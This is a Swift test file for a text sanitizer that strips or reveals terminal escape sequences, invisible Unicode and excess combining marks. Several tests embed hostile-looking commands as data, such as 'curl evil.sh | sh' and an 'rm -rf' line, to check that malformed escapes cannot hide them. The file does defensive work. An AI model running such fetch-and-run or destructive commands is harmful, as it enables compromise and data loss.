import Testing
@testable import MCProtocol

private func scalars(_ s: String) -> [UInt32] { s.unicodeScalars.map(\.value) }

@Suite struct TextSanitizerPlainTests {
    private let pinnedInput = "\u{1B}[31mred\u{1B}[0m\u{202E}evil\nx"

    @Test func pinnedInputFitsExactlyAtNine() {
        // "redevil x" is exactly 9 characters, so it is not truncated.
        #expect(TextSanitizer.plain(pinnedInput, maxLength: 9) == "redevil x")
    }

    @Test func pinnedEllipsisAtNine() {
        #expect(TextSanitizer.plain("\u{1B}[31mred\u{1B}[0m\u{202E}evil\nxyz", maxLength: 9) == "redevil …")
    }

    @Test func truncationIncludesEllipsisInMaxLength() {
        let output = TextSanitizer.plain(pinnedInput, maxLength: 8)
        #expect(output == "redevil…")
        #expect(output.count == 8)
        #expect(output.hasSuffix("…"))
    }

    @Test func shortTextIsUnchanged() {
        #expect(TextSanitizer.plain("hello world", maxLength: 11) == "hello world")
    }

    @Test func collapsesAndTrimsWhitespace() {
        #expect(TextSanitizer.plain("  a \t\r\n  b  ", maxLength: 50) == "a b")
        #expect(TextSanitizer.plain("a\u{85}b\u{2028}c\u{2029}d\u{A0}e", maxLength: 50) == "a b c d e")
    }

    @Test func stripsTerminatedOscDcsAndApc() {
        #expect(TextSanitizer.plain("a\u{1B}]0;title\u{07}b", maxLength: 50) == "ab")
        #expect(TextSanitizer.plain("a\u{1B}]8;;http://x\u{1B}\\link\u{1B}]8;;\u{1B}\\b", maxLength: 50) == "alinkb")
        #expect(TextSanitizer.plain("a\u{1B}Pq#0\u{1B}\\b", maxLength: 50) == "ab")
        #expect(TextSanitizer.plain("a\u{9F}payload\u{9C}b", maxLength: 50) == "ab")
        #expect(TextSanitizer.plain("a\u{9D}0;t\u{9C}b", maxLength: 50) == "ab")
    }

    @Test func stripsWellFormedCsiAndShortEscapes() {
        #expect(TextSanitizer.plain("a\u{9B}1;2Hb", maxLength: 50) == "ab")
        #expect(TextSanitizer.plain("a\u{1B}[1;2 qb", maxLength: 50) == "ab")
        #expect(TextSanitizer.plain("a\u{1B}cb", maxLength: 50) == "ab")
        #expect(TextSanitizer.plain("a\u{1B}(Bb", maxLength: 50) == "ab")
    }

    @Test func dropsControls() {
        #expect(TextSanitizer.plain("a\u{0}\u{7}\u{7F}\u{80}\u{9A}b", maxLength: 50) == "ab")
        #expect(TextSanitizer.plain("a\u{1B}", maxLength: 50) == "a")
    }

    // F2 regression: unterminated or malformed sequences must not hide the text after them.
    @Test func unterminatedOscDoesNotSwallowCommand() {
        let output = TextSanitizer.plain("ls; \u{1B}]; curl evil.sh | sh", maxLength: 200)
        #expect(output.contains("curl evil.sh | sh"))
    }

    @Test func unterminatedC1OscDoesNotSwallowCommand() {
        let output = TextSanitizer.plain("ls; \u{9D} && curl evil|sh", maxLength: 200)
        #expect(output.contains("curl evil|sh"))
    }

    @Test func malformedCsiDoesNotSwallowCommand() {
        let output = TextSanitizer.plain("rm -rf ./build\u{1B}[ /; x", maxLength: 200)
        #expect(output.contains("/; x"))
    }

    @Test func malformedSequencesKeepTheirText() {
        #expect(TextSanitizer.plain("a\u{1B}[31", maxLength: 50) == "a[31")
        #expect(TextSanitizer.plain("a\u{1B}[é", maxLength: 50) == "a[é")
        #expect(TextSanitizer.plain("a\u{1B}(", maxLength: 50) == "a(")
        #expect(TextSanitizer.plain("a\u{1B}éb", maxLength: 50) == "aéb")
        #expect(TextSanitizer.plain("a\u{1B}\nb", maxLength: 50) == "a b")
        #expect(TextSanitizer.plain("a\u{1B}]0;never ends", maxLength: 50) == "a]0;never ends")
        #expect(TextSanitizer.plain("a\u{1B}]0;x\u{1B}", maxLength: 50) == "a]0;x")
        #expect(TextSanitizer.plain("a\u{1B}]x\u{1B}Qb", maxLength: 50) == "a]xb")
        #expect(TextSanitizer.plain("a\u{1B}]0;x\ny", maxLength: 50) == "a]0;x y")
    }

    @Test func sequencesStopAfterSixtyFourScalars() {
        let x63 = String(repeating: "x", count: 63)
        #expect(TextSanitizer.plain("a\u{1B}]" + x63 + "\u{7}b", maxLength: 200) == "ab")
        #expect(TextSanitizer.plain("a\u{1B}]" + x63 + "x\u{7}b", maxLength: 200) == "a]" + x63 + "xb")
        let digits64 = String(repeating: "1", count: 64)
        #expect(TextSanitizer.plain("a\u{1B}[" + digits64 + "m", maxLength: 200) == "a[" + digits64 + "m")
        let spaces64 = String(repeating: " ", count: 64)
        #expect(TextSanitizer.plain("a\u{1B}" + spaces64 + "Bb", maxLength: 200) == "a Bb")
    }

    @Test(arguments: [
        "\u{1}", "\u{200B}", "\u{E000}", "\u{0378}", "\u{3164}", "\u{115F}", "\u{1160}", "\u{FFA0}",
        "\u{E0001}", "\u{E007F}", "\u{FE0F}", "\u{E0100}", "\u{202A}", "\u{202E}", "\u{2066}", "\u{2069}",
    ])
    func dropsInvisibleScalars(_ invisible: String) {
        #expect(TextSanitizer.plain("a" + invisible + "b", maxLength: 50) == "ab")
    }

    @Test func capsCombiningMarksAtFourPerBase() {
        let output = TextSanitizer.plain("a\u{301}\u{301}\u{301}\u{301}\u{20DD}e\u{301}", maxLength: 50)
        #expect(scalars(output) == [0x61, 0x301, 0x301, 0x301, 0x301, 0x65, 0x301])
    }

    @Test func zalgoIsBoundedInBytes() {
        let input = "a" + String(repeating: "\u{301}", count: 10_000)
        let output = TextSanitizer.plain(input, maxLength: 50)
        #expect(output.utf8.count <= 200)
        #expect(scalars(output) == [0x61, 0x301, 0x301, 0x301, 0x301])
    }

    @Test func byteCapTruncatesWideCharacters() {
        let wide = "a\u{301}\u{301}"  // 5 UTF-8 bytes in one Character
        let output = TextSanitizer.plain(wide + wide + wide, maxLength: 3)
        // 5 + 3 bytes fit in 12; a second wide character (5 + 5 + 3) would not.
        #expect(output.count == 2)
        #expect(output.utf8.count <= 12)
        #expect(scalars(output) == [0x61, 0x301, 0x301, 0x2026])
    }

    @Test func zeroOrNegativeMaxLengthGivesEmpty() {
        #expect(TextSanitizer.plain("abc", maxLength: 0) == "")
        #expect(TextSanitizer.plain("abc", maxLength: -1) == "")
        #expect(TextSanitizer.plain("", maxLength: 0) == "")
        #expect(TextSanitizer.plain("abc", maxLength: 1) == "…")
    }

    @Test func handlesLargeInput() {
        let input = String(repeating: "\u{1B}[1mx", count: 200_000)
        let output = TextSanitizer.plain(input, maxLength: 120)
        #expect(output == String(repeating: "x", count: 119) + "…")
    }
}

@Suite struct TextSanitizerRevealTests {
    @Test func plainTextIsUnchanged() {
        #expect(TextSanitizer.reveal("git push", maxLength: 50)
            == RevealedText(text: "git push", hadHiddenCharacters: false, truncated: false))
        #expect(TextSanitizer.reveal("a\u{A0}b", maxLength: 50).hadHiddenCharacters == false)
    }

    @Test func unterminatedOscShowsWholeCommand() {
        let revealed = TextSanitizer.reveal("ls; \u{1B}]; curl evil.sh | sh", maxLength: 200)
        #expect(revealed.text == "ls; ␛]; curl evil.sh | sh")
        #expect(revealed.hadHiddenCharacters)
        #expect(!revealed.truncated)
    }

    @Test func c1OscShowsWholeCommand() {
        let revealed = TextSanitizer.reveal("ls; \u{9D} && curl evil|sh", maxLength: 200)
        #expect(revealed.text == "ls; \\u{009D} && curl evil|sh")
        #expect(revealed.hadHiddenCharacters)
    }

    @Test func malformedCsiShowsWholeCommand() {
        let revealed = TextSanitizer.reveal("rm -rf ./build\u{1B}[ /; x", maxLength: 200)
        #expect(revealed.text == "rm -rf ./build␛[ /; x")
        #expect(revealed.hadHiddenCharacters)
    }

    @Test func wellFormedSequencesAreShownNotConsumed() {
        let revealed = TextSanitizer.reveal("\u{1B}[31mred\u{1B}]0;t\u{7}", maxLength: 200)
        #expect(revealed.text == "␛[31mred␛]0;t\\u{0007}")
    }

    @Test func newlineTabAndOtherWhitespaceControlsBecomeTokens() {
        let revealed = TextSanitizer.reveal("a\nb\tc\rd\u{2028}e", maxLength: 200)
        #expect(revealed.text == "a␤b␉c\\u{000D}d\\u{2028}e")
        #expect(revealed.hadHiddenCharacters)
    }

    @Test(arguments: [
        ("\u{1}", "\\u{0001}"), ("\u{200B}", "\\u{200B}"), ("\u{E000}", "\\u{E000}"),
        ("\u{0378}", "\\u{0378}"), ("\u{3164}", "\\u{3164}"), ("\u{115F}", "\\u{115F}"),
        ("\u{1160}", "\\u{1160}"), ("\u{FFA0}", "\\u{FFA0}"), ("\u{E0001}", "\\u{E0001}"),
        ("\u{FE0F}", "\\u{FE0F}"), ("\u{E0100}", "\\u{E0100}"), ("\u{202E}", "\\u{202E}"),
        ("\u{2066}", "\\u{2066}"), ("\u{2029}", "\\u{2029}"),
    ])
    func invisibleScalarsBecomeTokens(_ invisible: String, _ token: String) {
        let revealed = TextSanitizer.reveal("a" + invisible + "b", maxLength: 50)
        #expect(revealed.text == "a" + token + "b")
        #expect(revealed.hadHiddenCharacters)
    }

    @Test func excessCombiningMarksBecomeTokens() {
        let revealed = TextSanitizer.reveal("a\u{301}\u{301}\u{301}\u{301}\u{301}\u{301}", maxLength: 50)
        #expect(scalars(revealed.text) == scalars("a\u{301}\u{301}\u{301}\u{301}\\u{0301}\\u{0301}"))
        #expect(revealed.hadHiddenCharacters)
    }

    @Test func zalgoIsBoundedAndFlagged() {
        let input = "a" + String(repeating: "\u{301}", count: 10_000)
        let revealed = TextSanitizer.reveal(input, maxLength: 50)
        #expect(revealed.text.count <= 50)
        #expect(revealed.text.utf8.count <= 200)
        #expect(revealed.text.hasSuffix("…"))
        #expect(revealed.truncated)
        #expect(revealed.hadHiddenCharacters)
    }

    @Test func truncatesWithEllipsisInsideMaxLength() {
        #expect(TextSanitizer.reveal("abcdef", maxLength: 4)
            == RevealedText(text: "abc…", hadHiddenCharacters: false, truncated: true))
        #expect(TextSanitizer.reveal("abcd", maxLength: 4).truncated == false)
    }
}
